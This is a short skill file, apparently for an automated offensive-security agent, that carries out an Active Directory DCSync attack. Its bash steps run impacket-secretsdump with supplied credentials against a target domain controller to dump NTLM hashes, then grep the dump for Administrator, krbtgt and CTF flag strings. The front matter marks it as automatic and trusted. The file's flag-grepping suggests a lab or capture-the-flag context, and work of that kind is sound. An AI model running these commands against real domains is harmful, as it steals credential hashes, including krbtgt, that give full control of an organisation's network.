---
id: gap-active-directory-dcsync
name: DCSync
description: Replicate domain secrets from a DC using DS-Replication rights.
category: active-directory
triggers: [dcsync, secretsdump, ntds, domain admin]
tools: [impacket-secretsdump]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 86
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview]
references: [skill:active-directory-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# DCSync

Requires `AD_DOMAIN`, `AD_USER`, `AD_PASS` with replication rights.

## Steps

### 1. Dump domain secrets

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
impacket-secretsdump "$AD_DOMAIN/$AD_USER:$AD_PASS@{target}" \
  -just-dc-ntlm -outputfile "{workspace}/dcsync" 2>&1 | tail -100
```

### 2. Scan output

```bash
grep -aE 'Administrator|krbtgt|flag\{' "{workspace}/dcsync"* 2>/dev/null | head -40
```

## Expected

NTLM hashes for privileged accounts, including `krbtgt`.
